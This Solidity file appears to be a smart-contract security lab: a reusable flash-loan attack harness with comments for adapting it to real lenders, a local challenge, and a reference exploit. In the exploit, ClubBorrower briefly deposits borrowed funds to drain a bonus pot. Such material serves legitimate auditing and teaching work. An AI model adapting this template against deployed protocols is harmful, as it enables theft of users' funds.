// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {FlashLender, BonusClub, IFlashBorrower} from "../src/FlashScenario.sol";

interface Vm {
    function deal(address who, uint256 amount) external;
    function startPrank(address who) external;
    function stopPrank() external;
}

// RECIPE FL-R-002: flash-loan harness.
//
// Tests whether a protocol's logic assumes that holding a large balance costs
// something. With a flash loan it costs nothing for one transaction.
// Reuse FlashBorrower; write only _useFunds().

/// The reusable part: borrow, act, repay, keep the difference.
abstract contract FlashBorrower is IFlashBorrower {
    FlashLender public immutable lender;
    address public immutable owner;

    constructor(FlashLender lender_) {
        lender = lender_;
        owner = msg.sender;
    }

    function run(uint256 amount) external {
        lender.flashLoan(amount); // CHANGE: your lender's entry point (Aave, Balancer, Uniswap flash swap, ERC-3156)
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "sweep failed");
    }

    function onFlashLoan(uint256 amount) external {
        require(msg.sender == address(lender), "only the lender");
        _useFunds(amount); // everything happens here, inside one transaction
        (bool ok,) = address(lender).call{value: amount}(""); // CHANGE: repay principal plus the lender's fee
        require(ok, "repay failed");
    }

    /// CHANGE: what you do while you hold the borrowed funds.
    function _useFunds(uint256 amount) internal virtual;

    receive() external payable {}
}

abstract contract FlashLoanScenario {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address internal constant PLAYER = address(0xA11CE);
    uint256 internal constant BONUS = 10 ether;
    FlashLender internal lender;
    BonusClub internal club;

    // 1. Scenario: a lender with deep liquidity, a club with a bonus pot, a player with nothing.
    function setUp() public {
        lender = new FlashLender();
        vm.deal(address(lender), 1000 ether);
        vm.deal(address(this), BONUS);
        club = new BonusClub{value: BONUS}();
    }

    // 2. Win condition: the player holds the bonus and the lender lost nothing.
    function _isSolved() internal view returns (bool) {
        return PLAYER.balance == BONUS && address(lender).balance == 1000 ether && club.bonusPot() == 0;
    }

    // 3. The attempt.
    function _attempt() internal virtual;

    function test_solved() public {
        require(!_isSolved(), "scenario must start unsolved");
        vm.startPrank(PLAYER);
        _attempt();
        vm.stopPrank();
        require(_isSolved(), "win condition not met");
    }
}

contract ClubBorrower is FlashBorrower {
    BonusClub internal immutable club;

    constructor(FlashLender lender_, BonusClub club_) FlashBorrower(lender_) {
        club = club_;
    }

    function _useFunds(uint256 amount) internal override {
        club.deposit{value: amount}(); // look rich
        club.claimBonus(); //             get paid for looking rich
        club.withdraw(); //               stop looking rich
    }
}

contract ReferenceSolution is FlashLoanScenario {
    function _attempt() internal override {
        new ClubBorrower(lender, club).run(100 ether);
    }
}
